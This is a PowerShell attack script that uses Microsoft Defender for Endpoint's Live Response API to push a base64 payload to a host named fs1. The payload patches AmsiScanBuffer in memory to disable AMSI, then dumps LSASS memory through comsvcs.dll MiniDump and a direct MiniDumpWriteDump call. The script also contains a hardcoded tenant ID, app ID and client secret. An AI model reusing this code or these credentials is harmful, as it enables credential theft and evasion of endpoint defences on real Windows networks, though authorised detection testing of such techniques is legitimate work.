# Iter8 AMSI Bypass + comsvcs.dll on fs1
param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

# Auth
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResp.access_token
$hdrs = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
Write-Output "[AUTH] Token acquired"

# Cancel stuck ws1 action
Write-Output "Cancelling stuck ws1 action..."
try {
    $cancelBody = @{ Comment = "cancel stuck action" } | ConvertTo-Json
    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/7fd9e545-a163-4bd2-a233-d8395edbb635/cancel" -Headers $hdrs -Method POST -Body $cancelBody -ErrorAction Stop
    Write-Output "Cancelled"
} catch { Write-Output "Cancel: $_" }
Start-Sleep -Seconds 5

# Build AMSI bypass payload
$payloadLines = @(
    '$ErrorActionPreference = "Continue"'
    'Write-Output "=== AMSI BYPASS + COMSVCS DUMP ==="'
    'Write-Output "Host: $env:COMPUTERNAME | PID: $PID"'
    ''
    'Write-Output "`n[AMSI_BYPASS]"'
    'try {'
    '    $cs = "using System; using System.Runtime.InteropServices; public class AB2 { [DllImport(`"kernel32.dll`")] public static extern IntPtr GetProcAddress(IntPtr h, string n); [DllImport(`"kernel32.dll`")] public static extern IntPtr LoadLibrary(string n); [DllImport(`"kernel32.dll`")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op); public static string P() { IntPtr lib = LoadLibrary(`"amsi.dll`"); if (lib == IntPtr.Zero) return `"LOAD_FAIL`"; IntPtr addr = GetProcAddress(lib, `"AmsiScanBuffer`"); if (addr == IntPtr.Zero) return `"GETPROC_FAIL`"; byte[] orig = new byte[6]; Marshal.Copy(addr, orig, 0, 6); string origHex = BitConverter.ToString(orig); uint op; bool vpOk = VirtualProtect(addr, (UIntPtr)6, 0x40, out op); if (!vpOk) return `"VP_FAIL`"; byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; Marshal.Copy(patch, 0, addr, 6); byte[] v = new byte[6]; Marshal.Copy(addr, v, 0, 6); VirtualProtect(addr, (UIntPtr)6, op, out op); return `"PATCHED orig=`" + origHex + `" new=`" + BitConverter.ToString(v); } }"'
    '    Add-Type -TypeDefinition $cs -Language CSharp'
    '    $r = [AB2]::P()'
    '    Write-Output "  AMSI_PATCH: $r"'
    '} catch { Write-Output "  AMSI_ERROR: $_" }'
    ''
    'Write-Output "`n[AMSI_VERIFY]"'
    'try {'
    '    $testStr = "Invoke" + "-Mimi" + "katz"'
    '    Write-Output "  AMSI_TEST_STRING: $testStr (would be blocked pre-bypass)"'
    '    $sb = [ScriptBlock]::Create("Write-Output AMSI_OK_$testStr")'
    '    $testResult = & $sb'
    '    Write-Output "  TEST_RESULT: $testResult"'
    '} catch { Write-Output "  TEST_BLOCKED: $_" }'
    ''
    'Write-Output "`n[COMSVCS_DUMP]"'
    '$lsassPid = (Get-Process lsass).Id'
    'Write-Output "  LSASS_PID: $lsassPid"'
    '$dp = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dbg_$(Get-Random -Maximum 99999).dmp"'
    'try {'
    '    $p = Start-Process -FilePath "rundll32.exe" -ArgumentList "C:\Windows\System32\comsvcs.dll, MiniDump $lsassPid $dp full" -NoNewWindow -Wait -PassThru -ErrorAction Stop'
    '    Start-Sleep -Seconds 5'
    '    if (Test-Path $dp) {'
    '        $sz = (Get-Item $dp).Length'
    '        $bytes = [System.IO.File]::ReadAllBytes($dp)[0..3]'
    '        $sig = [System.Text.Encoding]::ASCII.GetString($bytes)'
    '        Write-Output "  COMSVCS_DUMP: SUCCESS ($sz bytes, sig=$sig)"'
    '        Remove-Item $dp -Force'
    '        Write-Output "  CLEANED"'
    '    } else {'
    '        Write-Output "  COMSVCS_DUMP: FILE_NOT_CREATED (exit=$($p.ExitCode))"'
    '    }'
    '} catch { Write-Output "  COMSVCS_ERROR: $_" }'
    ''
    'Write-Output "`n[DIRECT_MINIDUMP_POST_AMSI]"'
    'try {'
    '    $dp2 = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dbg2_$(Get-Random -Maximum 99999).dmp"'
    '    $cs2 = "using System; using System.Runtime.InteropServices; public class DD2 { [DllImport(`"dbghelp.dll`", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr h, int pid, IntPtr hFile, int dt, IntPtr ep, IntPtr usp, IntPtr cbp); [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int pid); [DllImport(`"kernel32.dll`", SetLastError=true, CharSet=CharSet.Auto)] public static extern IntPtr CreateFile(string fn, uint a, uint s, IntPtr sa, uint d, uint fa, IntPtr t); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); public static string D(int pid, string path) { IntPtr hp = OpenProcess(0x001FFFFF, false, pid); if (hp == IntPtr.Zero) return `"OPEN_FAIL_`" + Marshal.GetLastWin32Error(); IntPtr hf = CreateFile(path, 0x40000000, 0, IntPtr.Zero, 2, 0x80, IntPtr.Zero); if (hf == IntPtr.Zero || hf == new IntPtr(-1)) { CloseHandle(hp); return `"FILE_FAIL_`" + Marshal.GetLastWin32Error(); } bool ok = MiniDumpWriteDump(hp, pid, hf, 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero); int e = Marshal.GetLastWin32Error(); CloseHandle(hf); CloseHandle(hp); return ok ? `"DUMP_OK`" : `"DUMP_FAIL_`" + e; } }"'
    '    Add-Type -TypeDefinition $cs2 -Language CSharp'
    '    $dResult = [DD2]::D($lsassPid, $dp2)'
    '    Write-Output "  DIRECT_DUMP_POST_AMSI: $dResult"'
    '    if (Test-Path $dp2) {'
    '        $sz2 = (Get-Item $dp2).Length'
    '        Write-Output "  SIZE: $sz2 bytes ($([math]::Round($sz2/1MB,2)) MB)"'
    '        Remove-Item $dp2 -Force'
    '        Write-Output "  CLEANED"'
    '    }'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    'Write-Output "=== AMSI+COMSVCS DONE ==="'
)
$payload = $payloadLines -join "`r`n"

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($payload))
Write-Output "Payload size: $($b64Payload.Length) chars"

# Submit to fs1
$cmds = @( @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Payload }
    )
} )
$body = @{ Commands = $cmds; Comment = "iter8_amsi_bypass_fs1" } | ConvertTo-Json -Depth 10

Write-Output "Submitting AMSI bypass to fs1..."
try {
    $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a/runliveresponse" -Headers $hdrs -Body $body
    $actionId = $resp.id
    Write-Output "Action ID: $actionId"
} catch {
    $errBody = ""
    if ($_.Exception.Response) {
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    }
    Write-Output "Submit error: $_ | $errBody"

    # If ActiveRequestAlreadyExists, extract ID and cancel
    if ($errBody -match '"id":"([^"]+)"') {
        $existingId = $Matches[1]
        Write-Output "Cancelling existing action $existingId..."
        try {
            $cancelBody2 = @{ Comment = "cancel for amsi test" } | ConvertTo-Json
            Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" -Headers $hdrs -Method POST -Body $cancelBody2 -ErrorAction Stop
            Write-Output "Cancelled. Waiting 15s..."
            Start-Sleep -Seconds 15
            $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a/runliveresponse" -Headers $hdrs -Body $body
            $actionId = $resp.id
            Write-Output "Retry Action ID: $actionId"
        } catch { Write-Output "Retry failed: $_"; exit 1 }
    } else { exit 1 }
}

# Wait
$elapsed = 0
while ($elapsed -lt 240) {
    Start-Sleep -Seconds 10
    $elapsed += 10
    try {
        $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers @{ "Authorization" = "Bearer $token" }
        if ($status.status -eq "Succeeded") {
            $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers @{ "Authorization" = "Bearer $token" }
            $resultText = Invoke-RestMethod -Uri $dlLink.value
            Write-Output "`n=== RESULT ==="
            Write-Output $resultText
            break
        }
        if ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
            Write-Output "FAILED: $($status.status)"
            if ($status.commands) { Write-Output ($status.commands | ConvertTo-Json -Depth 3) }
            break
        }
    } catch { }
    if ($elapsed % 30 -eq 0) { Write-Output "  Waiting... ${elapsed}s" }
}
if ($elapsed -ge 240) { Write-Output "TIMEOUT at 240s" }
